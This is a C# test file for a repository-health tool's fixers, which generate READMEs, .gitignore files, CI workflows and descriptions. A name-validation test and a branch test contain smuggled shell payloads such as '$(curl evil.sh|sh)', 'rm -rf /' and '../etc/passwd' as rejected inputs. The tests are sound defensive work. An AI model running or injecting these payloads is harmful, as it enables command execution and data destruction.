using RepoHealthMonitor.Api.Checkers;
using RepoHealthMonitor.Api.Fixes;
using RepoHealthMonitor.Api.Models;

namespace RepoHealthMonitor.Api.Tests.Fixes;

/// <summary>
/// The suggestions are checked against the real checkers: whatever a fixer proposes, once it is applied the
/// check that failed must pass. That is what makes the suggestions trustworthy rather than merely plausible.
/// </summary>
public class FixerTests
{
    private static readonly RuleConfig Rules = new();

    private static FixContext Context(
        string? language = "C#", string[]? files = null, string? readme = null, string? readmePath = null,
        string? gitignore = null, string? description = null, string? license = null, string[]? sections = null,
        string branch = "main", int minLength = 200, bool multipleReadmes = false) =>
        new("demo", "https://github.com/pero-grubac/demo", branch, description, language, license, files ?? [],
            readmePath ?? (readme is null ? null : "README.md"), readme, gitignore,
            sections ?? ["description", "installation", "usage"], minLength, multipleReadmes);

    /// <summary>The repository after a suggestion is applied: created files in full, appended text after what is there.</summary>
    private static string Apply(FixFile file, string? existing) =>
        file.Action == FixAction.Create ? file.Content : existing + (existing!.EndsWith('\n') ? "\n" : "\n\n") + file.Content;

    private static RepositoryData Data(string? readme = null, string? gitignore = null, string[]? files = null, string? description = null) =>
        new() { Name = "demo", ReadmeContent = readme, GitignoreContent = gitignore, FilePaths = files ?? [], Description = description };

    // ---- README ------------------------------------------------------------------------------------

    [Fact]
    public void A_missing_readme_is_created_and_then_passes_the_readme_check()
    {
        var suggestion = new ReadmeFixer().Suggest("readme.missing", Context(description: "A small demo project."));

        var file = Assert.Single(suggestion.Files);
        Assert.Equal("README.md", file.Path);
        Assert.Equal(FixAction.Create, file.Action);
        Assert.Contains("# demo", file.Content);
        Assert.Contains("A small demo project.", file.Content);
        Assert.Equal("readme.ok", new ReadmeChecker().Check(Data(readme: file.Content), Rules).Code);
    }

    [Fact]
    public void Missing_sections_are_appended_and_then_the_check_passes_without_touching_the_rest()
    {
        var existing = "# demo\n\n" + new string('x', 230) + "\n\n## Usage\n\nRun it.\n";
        Assert.Equal("readme.missing_sections", new ReadmeChecker().Check(Data(readme: existing), Rules).Code); // installation is missing

        var suggestion = new ReadmeFixer().Suggest("readme.missing_sections", Context(readme: existing));

        var file = Assert.Single(suggestion.Files);
        Assert.Equal(FixAction.Append, file.Action);
        Assert.Contains("## Installation", file.Content);
        Assert.DoesNotContain("## Usage", file.Content); // it has that one already
        var result = Apply(file, existing);
        Assert.StartsWith(existing, result);
        Assert.Equal("readme.ok", new ReadmeChecker().Check(Data(readme: result), Rules).Code);
    }

    [Fact]
    public void Each_section_the_skeleton_writes_is_recognised_by_the_checker_on_its_own()
    {
        foreach (var section in new[] { "description", "installation", "usage", "license" })
        {
            var suggestion = new ReadmeFixer().Suggest("readme.missing", Context(sections: [section]));
            var readme = suggestion.Files[0].Content + new string('.', 300); // long enough, so only the section is in question

            var rules = new RuleConfig { RequiredReadmeSections = [section] };
            Assert.Equal("readme.ok", new ReadmeChecker().Check(Data(readme: readme), rules).Code);
        }
    }

    [Fact]
    public void The_skeleton_follows_the_rules_about_which_sections_are_required()
    {
        var suggestion = new ReadmeFixer().Suggest("readme.missing", Context(sections: ["license"]));

        var content = suggestion.Files[0].Content;
        Assert.Contains("## License", content);
        Assert.DoesNotContain("## Installation", content);
        Assert.DoesNotContain("## Usage", content);
    }

    [Fact]
    public void The_sections_come_in_a_fixed_readable_order_whatever_order_the_rules_list_them()
    {
        var content = new ReadmeFixer().Suggest("readme.missing", Context(sections: ["usage", "license", "installation", "description"])).Files[0].Content;

        var positions = new[] { "## Description", "## Installation", "## Usage", "## License" }.Select(h => content.IndexOf(h, StringComparison.Ordinal)).ToList();
        Assert.All(positions, p => Assert.True(p >= 0));
        Assert.Equal(positions.Order(), positions);
    }

    [Theory]
    [InlineData("C#", new[] { "demo.sln" }, "dotnet restore", "dotnet run")]
    [InlineData("TypeScript", new[] { "package.json" }, "npm install", "npm start")]
    [InlineData("Go", new[] { "go.mod" }, "go build ./...", "go run .")]
    public void The_install_and_run_commands_match_the_kind_of_project(string language, string[] files, string install, string run)
    {
        var content = new ReadmeFixer().Suggest("readme.missing", Context(language, files)).Files[0].Content;

        Assert.Contains(install, content);
        Assert.Contains(run, content);
        Assert.Contains("git clone https://github.com/pero-grubac/demo.git", content);
    }

    [Fact]
    public void An_unknown_kind_of_project_gets_no_invented_commands()
    {
        var content = new ReadmeFixer().Suggest("readme.missing", Context("Brainfuck", [])).Files[0].Content;

        Assert.Contains("git clone", content);
        Assert.DoesNotContain("npm", content);
        Assert.DoesNotContain("dotnet", content);
    }

    [Fact]
    public void The_license_section_names_the_license_when_it_is_known_and_asks_when_it_is_not()
    {
        Assert.Contains("MIT license", new ReadmeFixer().Suggest("readme.missing", Context(sections: ["license"], license: "MIT")).Files[0].Content);
        Assert.Contains("State the license", new ReadmeFixer().Suggest("readme.missing", Context(sections: ["license"], license: "NOASSERTION")).Files[0].Content);
        Assert.Contains("State the license", new ReadmeFixer().Suggest("readme.missing", Context(sections: ["license"])).Files[0].Content);
    }

    [Fact]
    public void A_readme_that_has_every_section_but_is_short_gets_no_file_and_says_why()
    {
        var suggestion = new ReadmeFixer().Suggest("readme.too_short",
            Context(readme: "# demo\n\nAbout this project, described in one sentence.\n\n## Installation\nx\n\n## Usage\ny\n"));

        Assert.False(suggestion.Available);
        Assert.Empty(suggestion.Files);
        Assert.Contains("more detail", suggestion.Reason);
    }

    [Fact]
    public void A_readme_that_is_not_markdown_is_never_appended_to()
    {
        var suggestion = new ReadmeFixer().Suggest("readme.missing_sections", Context(readme: "Title\n=====\nSome text.", readmePath: "README.rst"));

        Assert.False(suggestion.Available);
        Assert.Contains("not a Markdown file", suggestion.Reason);
    }

    [Fact]
    public void The_suggestion_is_worked_out_from_the_readme_as_it_is_now_not_from_the_code_that_was_scanned()
    {
        // The scan said "missing sections", but the README has since been completed.
        var complete = "# demo\n\n" + new string('x', 230) + "\n\n## Installation\nx\n\n## Usage\ny\n";

        var suggestion = new ReadmeFixer().Suggest("readme.missing_sections", Context(readme: complete));

        Assert.False(suggestion.Available);
    }

    // ---- .gitignore --------------------------------------------------------------------------------

    [Theory]
    [InlineData("C#", "demo.sln", "bin/")]
    [InlineData("TypeScript", "package.json", "node_modules/")]
    [InlineData("Python", "requirements.txt", "__pycache__/")]
    [InlineData("Java", "pom.xml", "target/")]
    [InlineData("Go", "go.mod", "vendor/")]
    [InlineData("Rust", "Cargo.toml", "target/")]
    [InlineData("Dart", "pubspec.yaml", ".dart_tool/")]
    [InlineData("PHP", "composer.json", "vendor/")]
    public void A_missing_gitignore_is_created_for_the_language_and_then_passes_the_check(string language, string buildFile, string expected)
    {
        var suggestion = new GitignoreFixer().Suggest("gitignore.missing", Context(language, [buildFile]));

        var file = Assert.Single(suggestion.Files);
        Assert.Equal(".gitignore", file.Path);
        Assert.Equal(FixAction.Create, file.Action);
        Assert.Contains(expected, file.Content.Split('\n'));
        Assert.Equal("gitignore.ok", new GitignoreChecker().Check(Data(gitignore: file.Content), Rules).Code);
    }

    [Fact]
    public void Every_gitignore_also_keeps_secrets_and_editor_files_out()
    {
        var lines = new GitignoreFixer().Suggest("gitignore.missing", Context("C#", ["demo.sln"])).Files[0].Content.Split('\n');

        Assert.Contains(".env", lines);
        Assert.Contains(".DS_Store", lines);
        Assert.Contains(".idea/", lines);
    }

    [Fact]
    public void An_unknown_language_still_gets_the_common_patterns()
    {
        var file = new GitignoreFixer().Suggest("gitignore.missing", Context("Brainfuck", [])).Files[0];

        Assert.Equal("gitignore.ok", new GitignoreChecker().Check(Data(gitignore: file.Content), Rules).Code);
    }

    [Fact]
    public void A_bare_gitignore_is_topped_up_without_repeating_what_it_has()
    {
        var existing = "bin/\nobj/\n";
        Assert.Equal("gitignore.minimal", new GitignoreChecker().Check(Data(gitignore: existing), Rules).Code);

        var file = Assert.Single(new GitignoreFixer().Suggest("gitignore.minimal", Context("C#", ["demo.sln"], gitignore: existing)).Files);

        Assert.Equal(FixAction.Append, file.Action);
        var added = file.Content.Split('\n').Where(l => l.Length > 0 && l[0] != '#').ToList();
        Assert.DoesNotContain("bin/", added);
        Assert.DoesNotContain("obj/", added);
        Assert.Contains(".vs/", added);
        Assert.Equal(added.Count, added.Distinct().Count());
        Assert.Equal("gitignore.ok", new GitignoreChecker().Check(Data(gitignore: Apply(file, existing)), Rules).Code);
    }

    [Fact]
    public void A_gitignore_that_already_has_everything_is_left_alone()
    {
        var full = new GitignoreFixer().Suggest("gitignore.missing", Context("C#", ["demo.sln"])).Files[0].Content;

        var suggestion = new GitignoreFixer().Suggest("gitignore.minimal", Context("C#", ["demo.sln"], gitignore: full));

        Assert.False(suggestion.Available);
    }

    [Fact]
    public void An_appended_gitignore_starts_on_a_new_line_and_keeps_what_was_there()
    {
        var existing = "bin/\nobj/"; // no trailing newline
        var file = new GitignoreFixer().Suggest("gitignore.minimal", Context("C#", ["demo.sln"], gitignore: existing)).Files[0];

        var result = Apply(file, existing);

        Assert.StartsWith("bin/\nobj/\n\n#", result);
    }

    // ---- CI ----------------------------------------------------------------------------------------

    [Theory]
    [InlineData("TypeScript", new[] { "package.json", "package-lock.json" }, "npm ci")]
    [InlineData("TypeScript", new[] { "package.json" }, "npm install")]
    [InlineData("Python", new[] { "requirements.txt" }, "pip install -r requirements.txt")]
    [InlineData("Java", new[] { "pom.xml" }, "mvn --batch-mode verify")]
    [InlineData("Java", new[] { "build.gradle", "gradlew" }, "./gradlew build")]
    [InlineData("Java", new[] { "build.gradle" }, "gradle build")]
    [InlineData("Go", new[] { "go.mod" }, "go test ./...")]
    [InlineData("Rust", new[] { "Cargo.toml" }, "cargo test")]
    [InlineData("Dart", new[] { "pubspec.yaml", "android/build.gradle" }, "flutter test")]
    [InlineData("Dart", new[] { "pubspec.yaml", "bin/main.dart" }, "dart test")]
    public void A_workflow_uses_the_commands_the_build_files_call_for_and_then_passes_the_ci_check(string language, string[] files, string command)
    {
        var suggestion = new CiFixer().Suggest("cicd.missing", Context(language, files));

        var file = Assert.Single(suggestion.Files);
        Assert.Equal(".github/workflows/ci.yml", file.Path);
        Assert.Equal(FixAction.Create, file.Action);
        Assert.Contains(command, file.Content);
        Assert.Equal("cicd.ok", new CiCdChecker().Check(Data(files: [.. files, file.Path]), Rules).Code);
    }

    [Fact]
    public void The_dotnet_workflow_builds_the_shallowest_solution()
    {
        var file = new CiFixer().Suggest("cicd.missing", Context("C#", ["src/App/App.csproj", "src/Deep/Er/x.sln", "Demo.slnx", "tests/T.csproj"])).Files[0];

        Assert.Contains("dotnet build \"Demo.slnx\"", file.Content);
        Assert.DoesNotContain("App.csproj", file.Content);
    }

    [Fact]
    public void Without_a_solution_the_dotnet_workflow_builds_the_first_project()
    {
        var file = new CiFixer().Suggest("cicd.missing", Context("C#", ["src/App/App.csproj"])).Files[0];

        Assert.Contains("dotnet restore \"src/App/App.csproj\"", file.Content);
    }

    [Fact]
    public void The_workflow_watches_the_repositorys_own_default_branch()
    {
        var content = new CiFixer().Suggest("cicd.missing", Context("Go", ["go.mod"], branch: "develop")).Files[0].Content;

        Assert.Equal(2, content.Split("branches: [\"develop\"]").Length - 1);
        Assert.DoesNotContain("\"main\"", content);
    }

    [Fact]
    public void A_workflow_is_plain_well_formed_yaml_text()
    {
        foreach (var (language, files) in new[] { ("C#", new[] { "a.sln" }), ("TypeScript", ["package.json"]), ("Python", ["requirements.txt"]), ("Go", ["go.mod"]) })
        {
            var content = new CiFixer().Suggest("cicd.missing", Context(language, files)).Files[0].Content;

            Assert.DoesNotContain('\t', content);
            Assert.DoesNotContain('\r', content);
            Assert.EndsWith("\n", content);
            Assert.StartsWith("name: CI\n\non:\n", content);
            Assert.Contains("\njobs:\n  build:\n    runs-on: ubuntu-latest\n    timeout-minutes: 15\n    steps:\n      - name: Check out the code\n        uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n", content);
            Assert.All(content.Split('\n').Where(l => l.Length > 0), l => Assert.True(l.TrimStart(' ').Length > 0 && (l.Length - l.TrimStart(' ').Length) % 2 == 0, $"odd indentation: {l}"));
        }
    }

    [Fact]
    public void Every_workflow_is_written_to_be_safe_to_run_read_only_token_time_limited_and_free_of_secrets()
    {
        var samples = new[]
        {
            ("C#", new[] { "a.sln" }), ("TypeScript", ["package.json"]), ("Python", ["requirements.txt"]), ("Java", ["pom.xml"]),
            ("Java", ["build.gradle", "gradlew"]), ("Go", ["go.mod"]), ("Rust", ["Cargo.toml"]), ("Dart", ["pubspec.yaml", "android/x"]), ("Dart", ["pubspec.yaml", "bin/x.dart"]),
        };

        foreach (var (language, files) in samples)
        {
            var content = new CiFixer().Suggest("cicd.missing", Context(language, files)).Files[0].Content;

            Assert.Contains("\npermissions:\n  contents: read\n", content); // the workflow's token can only read
            Assert.Contains("timeout-minutes:", content); // a runaway build cannot run for hours
            Assert.Contains("persist-credentials: false", content); // the checkout does not leave a token behind
            Assert.DoesNotContain("pull_request_target", content); // never runs fork code with the repository's secrets
            Assert.DoesNotContain("secrets.", content);
            Assert.DoesNotContain("${{", content); // no expression that could carry attacker-controlled text into a command
            Assert.DoesNotContain("write", content.Replace("write-", ""), StringComparison.OrdinalIgnoreCase);
        }
    }

    [Fact]
    public void The_only_third_party_action_is_the_flutter_one_and_it_is_pinned_to_an_exact_commit()
    {
        var thirdParty = new List<string>();
        foreach (var (language, files) in new[] { ("C#", new[] { "a.sln" }), ("TypeScript", ["package.json"]), ("Python", ["requirements.txt"]), ("Java", ["pom.xml"]),
                     ("Java", ["build.gradle"]), ("Go", ["go.mod"]), ("Rust", ["Cargo.toml"]), ("Dart", ["pubspec.yaml", "android/x"]), ("Dart", ["pubspec.yaml", "bin/x.dart"]) })
        {
            var content = new CiFixer().Suggest("cicd.missing", Context(language, files)).Files[0].Content;
            thirdParty.AddRange(System.Text.RegularExpressions.Regex.Matches(content, @"uses: ([^\s]+)")
                .Select(m => m.Groups[1].Value).Where(u => !u.StartsWith("actions/") && !u.StartsWith("dart-lang/")));
        }

        Assert.All(thirdParty, u => Assert.Matches("^subosito/flutter-action@[0-9a-f]{40}$", u)); // a full commit id, not a moving tag
        Assert.NotEmpty(thirdParty);
    }

    [Theory]
    [InlineData("main", true)]
    [InlineData("release/1.2", true)]
    [InlineData("feature_x-y.z", true)]
    [InlineData("Lab3/ANOVA i kontrasti.sln", true)] // spaces are normal in file names
    [InlineData("a\"b", false)]
    [InlineData("a$(curl evil)", false)]
    [InlineData("a`id`", false)]
    [InlineData("a;rm -rf /", false)]
    [InlineData("a|b", false)]
    [InlineData("a&b", false)]
    [InlineData("a{b}", false)]
    [InlineData("a\nb", false)]
    [InlineData("a\\\b", false)]
    [InlineData("../etc/passwd", false)]
    [InlineData("-rf", false)]
    [InlineData(" lead", false)]
    [InlineData("", false)]
    public void Only_ordinary_names_may_be_written_into_a_workflow(string name, bool expected)
    {
        Assert.Equal(expected, CiTemplates.IsSafeName(name));
    }

    [Fact]
    public void A_branch_or_solution_with_unusual_characters_gets_no_workflow_and_a_reason()
    {
        var badBranch = new CiFixer().Suggest("cicd.missing", Context("TypeScript", ["package.json"], branch: "main$(curl evil.sh|sh)"));
        var badSolution = new CiFixer().Suggest("cicd.missing", Context("C#", ["x$(id).sln"]));

        Assert.False(badBranch.Available);
        Assert.Contains("unusual characters", badBranch.Reason);
        Assert.False(badSolution.Available);
        Assert.Contains("unusual characters", badSolution.Reason);
    }

    [Fact]
    public void The_workflow_builder_itself_refuses_an_unsafe_name_even_if_called_directly()
    {
        Assert.Throws<ArgumentException>(() => CiTemplates.Workflow(ProjectKind.Node, "main\nevil: true", ["package.json"]));
        Assert.Throws<ArgumentException>(() => CiTemplates.Workflow(ProjectKind.DotNet, "main", ["a" + (char)34 + ";x.sln"]));
    }

    [Theory]
    [InlineData(".github/workflows/ci.yml", true)]
    [InlineData(".github/anything", true)]
    [InlineData(".GitHub/Workflows/CI.yml", true)]
    [InlineData("/.github/workflows/ci.yml", true)]
    [InlineData(".github", true)]
    [InlineData(".github\\workflows\\ci.yml", true)]
    [InlineData("README.md", false)]
    [InlineData(".gitignore", false)]
    [InlineData("docs/.github/x", false)] // only the repository's own .github folder is the risk
    [InlineData("github/ci.yml", false)]
    public void Files_under_dot_github_are_protected_and_nothing_else_is(string path, bool protectedPath)
    {
        Assert.Equal(protectedPath, FixFile.IsProtectedPath(path));
        Assert.Equal(!protectedPath, new FixFile(path, FixAction.Create, "x", "e").CanCommit);
    }

    [Fact]
    public void The_ci_suggestion_is_a_file_to_copy_and_never_a_file_to_commit()
    {
        var file = new CiFixer().Suggest("cicd.missing", Context("TypeScript", ["package.json"])).Files[0];

        Assert.False(file.CanCommit);
        Assert.Contains("never writes files under .github/", file.Explanation);
    }

    [Theory]
    [InlineData("PHP", new[] { "composer.json" })]
    [InlineData("Ruby", new[] { "Gemfile" })]
    [InlineData("C++", new[] { "CMakeLists.txt" })]
    public void Kinds_without_a_template_get_no_workflow_and_a_reason(string language, string[] files)
    {
        var suggestion = new CiFixer().Suggest("cicd.missing", Context(language, files));

        Assert.False(suggestion.Available);
        Assert.Empty(suggestion.Files);
        Assert.NotNull(suggestion.Reason);
    }

    [Fact]
    public void A_language_name_alone_is_not_enough_to_write_a_workflow()
    {
        var suggestion = new CiFixer().Suggest("cicd.missing", Context("JavaScript", ["index.html", "style.css"]));

        Assert.False(suggestion.Available);
        Assert.Contains("No build file", suggestion.Reason);
    }

    [Fact]
    public void A_project_that_lives_in_a_subfolder_gets_no_guessed_workflow()
    {
        var suggestion = new CiFixer().Suggest("cicd.missing", Context("TypeScript", ["web/package.json", "README.md"]));

        Assert.False(suggestion.Available);
        Assert.Contains("subfolder", suggestion.Reason);
    }

    [Theory]
    [InlineData(".github/workflows/build.yml")]
    [InlineData(".github/workflows/ci.yml")]
    [InlineData(".gitlab-ci.yml")]
    [InlineData("Jenkinsfile")]
    [InlineData("azure-pipelines.yml")]
    public void If_ci_has_been_set_up_since_the_scan_nothing_is_suggested(string existing)
    {
        var suggestion = new CiFixer().Suggest("cicd.missing", Context("TypeScript", ["package.json", existing]));

        Assert.False(suggestion.Available);
        Assert.Empty(suggestion.Files);
        Assert.Contains("nothing to add", suggestion.Reason);
    }

    [Fact]
    public void A_gitignore_that_exists_but_could_not_be_read_is_never_created_over_or_added_to()
    {
        var suggestion = new GitignoreFixer().Suggest("gitignore.missing", Context("C#", ["demo.sln", ".gitignore"], gitignore: null));

        Assert.False(suggestion.Available);
        Assert.Empty(suggestion.Files);
        Assert.Contains("could not be read", suggestion.Reason);
    }

    // ---- which README, and how much of it is read ------------------------------------------------------

    [Fact]
    public void A_repository_with_more_than_one_readme_gets_nothing_appended_because_the_wrong_file_could_be_written()
    {
        var existing = "# demo" + new string('x', 300);

        var suggestion = new ReadmeFixer().Suggest("readme.missing_sections", Context(readme: existing, multipleReadmes: true));

        Assert.False(suggestion.Available);
        Assert.Empty(suggestion.Files);
        Assert.Contains("more than one README", suggestion.Reason);
    }

    [Fact]
    public void A_readme_that_is_not_at_the_top_of_the_repository_is_never_appended_to()
    {
        var suggestion = new ReadmeFixer().Suggest("readme.missing_sections", new FixContext(
            "demo", "https://github.com/o/demo", "main", null, "C#", null, ["demo.sln", ".github/README.md"], null, "# demo " + new string('x', 300), null,
            ["description", "installation", "usage"], 200));

        Assert.False(suggestion.Available);
        Assert.Contains("not at the top", suggestion.Reason);
    }

    [Theory]
    [InlineData(1, "README.md")]
    [InlineData(1, "readme.MD")]
    [InlineData(1, "README")]
    [InlineData(1, ".github/README.md")]
    [InlineData(1, "docs/readme.rst")]
    [InlineData(2, "README.md", ".github/README.md")]
    [InlineData(2, "README.md", "docs/README.md")]
    [InlineData(3, "README.md", ".github/README.md", "docs/README.md")]
    [InlineData(0, "src/README.md", "packages/a/README.md")] // GitHub does not look there
    [InlineData(0, "READMEX.md", "README.md.bak", "notes.md")]
    public void The_readmes_github_looks_for_are_counted_in_all_three_places_and_only_there(int expected, params string[] paths)
    {
        Assert.Equal(expected, FixService.ReadmeCount(paths));
    }

    [Fact]
    public void A_huge_line_of_brackets_does_not_tie_up_the_description_reader()
    {
        // An interpreted regex engine took seconds on inputs like these (quadratic in the line length). The engine this app uses does not,
        // but the size caps and timeouts mean it never depends on that.
        var watch = System.Diagnostics.Stopwatch.StartNew();

        foreach (var hostile in new[]
                 {
                     new string('[', 400_000),
                     string.Concat(Enumerable.Repeat("[](", 150_000)),
                     new string('*', 300_000) + "x",
                     "a " + string.Concat(Enumerable.Repeat("_a", 200_000)),
                     string.Concat(Enumerable.Repeat("[x](", 100_000)) + new string(')', 10),
                 })
        {
            DescriptionFixer.FromReadme(hostile); // any answer is fine, the point is that it comes back
        }

        Assert.True(watch.Elapsed < TimeSpan.FromSeconds(1), $"took {watch.Elapsed}"); // a tripwire: the compiled regexes are fast on these today, and the caps and timeouts keep it that way
    }

    [Fact]
    public void Only_the_start_of_a_readme_is_read_for_a_description_and_a_line_is_cut_short()
    {
        var late = new string('.', DescriptionFixer.MaxReadmeCharacters + 100) + "\nA sentence far too late to be read.";
        var longLine = "This first sentence is fine. " + new string('y', DescriptionFixer.MaxLineCharacters * 3);

        Assert.Null(DescriptionFixer.FromReadme("# T" + "\n" + late.Replace(".", "-")));
        Assert.Equal("This first sentence is fine.", DescriptionFixer.FromReadme(longLine));
    }

    [Fact]
    public void A_readme_built_to_be_slow_to_search_cannot_hold_up_a_scan_and_does_not_count_as_having_sections()
    {
        var watch = System.Diagnostics.Stopwatch.StartNew();
        var hostile = string.Concat(Enumerable.Repeat("#", 100_000)) + "  " + new string(' ', 100_000) + "x";

        var missing = ReadmeChecker.MissingSections(hostile, ["installation", "usage"]);
        var huge = ReadmeChecker.MissingSections(new string('a', ReadmeChecker.MaxSearchedCharacters * 3), ["installation"]);

        Assert.True(watch.Elapsed < TimeSpan.FromSeconds(10), $"took {watch.Elapsed}");
        Assert.Contains("installation", missing);
        Assert.Contains("installation", huge);
    }

    // ---- description -------------------------------------------------------------------------------

    [Theory]
    [InlineData("# Title\n\nA tool that checks repositories.\n\n## Usage\nrun", "A tool that checks repositories.")]
    [InlineData("A tool for checking repos. It does more. And more.", "A tool for checking repos.")]
    [InlineData("# Title\n[![Build](https://x/y.svg)](https://x)\n![logo](l.png)\n\nReal description starts here.", "Real description starts here.")]
    [InlineData("<h1>Title</h1>\n<img src='x'>\nHonest description of the project", "Honest description of the project")]
    [InlineData("```\ncode line that is long enough\n```\nThe actual description text.", "The actual description text.")]
    [InlineData("Some **bold** and `code` and [a link](https://x.y/z) here.", "Some bold and code and a link here.")]
    [InlineData("> A quoted description of the project.", "A quoted description of the project.")]
    [InlineData("| a | b |\n|---|---|\n\nAfter the table, the description.", "After the table, the description.")]
    [InlineData("- a bullet that is not a description\n\nThe description proper.", "The description proper.")]
    public void The_description_is_the_first_real_sentence_of_the_readme(string readme, string expected)
    {
        Assert.Equal(expected, DescriptionFixer.FromReadme(readme));
    }

    [Theory]
    [InlineData(null)]
    [InlineData("")]
    [InlineData("   \n  \n")]
    [InlineData("# Only a title\n\n## And a heading\n")]
    [InlineData("![badge](x.png)\n[![b](y.svg)](z)\n")]
    [InlineData("short\n")]
    public void A_readme_with_no_prose_gives_no_description(string? readme)
    {
        Assert.Null(DescriptionFixer.FromReadme(readme));
    }

    [Fact]
    public void A_long_first_line_is_cut_at_a_word_within_githubs_350_character_limit()
    {
        var readme = string.Join(' ', Enumerable.Repeat("word", 200)); // one 999-character sentence, no full stop

        var description = DescriptionFixer.FromReadme(readme)!;

        Assert.True(description.Length <= DescriptionFixer.MaxLength);
        Assert.EndsWith("…", description);
        Assert.DoesNotContain("wor…", description); // not cut in the middle of a word
    }

    [Fact]
    public void The_description_fix_is_text_to_copy_not_a_file()
    {
        var suggestion = new DescriptionFixer().Suggest("description.missing", Context(readme: "# T\n\nA useful little project.\n"));

        Assert.True(suggestion.Available);
        Assert.Empty(suggestion.Files);
        Assert.Equal("A useful little project.", suggestion.SuggestedDescription);
    }

    [Fact]
    public void Without_a_readme_there_is_nothing_to_draw_a_description_from()
    {
        var suggestion = new DescriptionFixer().Suggest("description.missing", Context());

        Assert.False(suggestion.Available);
        Assert.Contains("README", suggestion.Reason);
    }

    // ---- the suggestion inside the GitHub issue text -------------------------------------------------

    private static Issue AnIssue() => new()
    {
        RepositoryId = 1, CheckerKey = "readme", Code = "readme.missing", Severity = Severity.Critical, Title = "No README file found",
        OpenedAt = new DateTimeOffset(2026, 9, 1, 0, 0, 0, TimeSpan.Zero),
    };

    [Fact]
    public void A_suggestion_goes_before_the_footer_in_the_issue_text()
    {
        var body = RepoHealthMonitor.Api.Services.GitHubIssueService.BuildBody(AnIssue(), "README", null, "## Suggested fix\n\nDo this.");

        Assert.True(body.IndexOf("## Suggested fix", StringComparison.Ordinal) < body.IndexOf("Opened from RepoHealth Monitor", StringComparison.Ordinal));
        Assert.True(body.IndexOf("**Severity:**", StringComparison.Ordinal) < body.IndexOf("## Suggested fix", StringComparison.Ordinal));
    }

    [Fact]
    public void A_suggestion_that_would_push_the_text_past_githubs_limit_is_left_out_and_the_rest_stays()
    {
        var huge = "## Suggested fix\n\n" + new string('x', 66_000);

        var body = RepoHealthMonitor.Api.Services.GitHubIssueService.BuildBody(AnIssue(), "README", "No README file found", huge);

        Assert.DoesNotContain("Suggested fix", body);
        Assert.Contains("**Check:** README", body);
        Assert.True(body.Length < 65_536);
    }

    [Fact]
    public void Without_a_suggestion_the_text_is_exactly_what_it_was_before_suggestions_existed()
    {
        var plain = RepoHealthMonitor.Api.Services.GitHubIssueService.BuildBody(AnIssue(), "README", null);

        Assert.Equal(plain, RepoHealthMonitor.Api.Services.GitHubIssueService.BuildBody(AnIssue(), "README", null, null));
        Assert.DoesNotContain("Suggested", plain);
    }

    // ---- project detection -------------------------------------------------------------------------

    [Fact]
    public void A_project_with_two_kinds_of_build_file_follows_its_main_language()
    {
        string[] files = ["pom.xml", "frontend/package.json"];

        Assert.Equal(ProjectKind.JavaMaven, ProjectDetector.FromFiles("Java", files));
        Assert.Equal(ProjectKind.Node, ProjectDetector.FromFiles("TypeScript", files));
    }

    [Fact]
    public void Without_a_language_match_a_fixed_order_decides_so_the_answer_never_flips_between_scans()
    {
        Assert.Equal(ProjectKind.JavaMaven, ProjectDetector.FromFiles(null, ["package.json", "pom.xml"]));
        Assert.Equal(ProjectKind.DotNet, ProjectDetector.FromFiles("Shell", ["package.json", "App.csproj"]));
    }

    [Fact]
    public void Flutter_is_told_from_plain_dart_by_its_platform_folders()
    {
        Assert.Equal(ProjectKind.Flutter, ProjectDetector.FromFiles("Dart", ["pubspec.yaml", "android/app/build.gradle"]));
        Assert.Equal(ProjectKind.Flutter, ProjectDetector.FromFiles("Dart", ["pubspec.yaml", "lib/main.dart"]));
        Assert.Equal(ProjectKind.Dart, ProjectDetector.FromFiles("Dart", ["pubspec.yaml", "bin/tool.dart"]));
    }

    [Fact]
    public void A_gradle_file_inside_a_flutter_app_does_not_make_it_a_java_project()
    {
        Assert.Equal(ProjectKind.Flutter, ProjectDetector.FromFiles("Dart", ["pubspec.yaml", "android/build.gradle", "lib/main.dart"]));
    }

    [Fact]
    public void No_build_files_means_unknown()
    {
        Assert.Equal(ProjectKind.Unknown, ProjectDetector.FromFiles("C#", ["README.md", "notes.txt"]));
    }
}
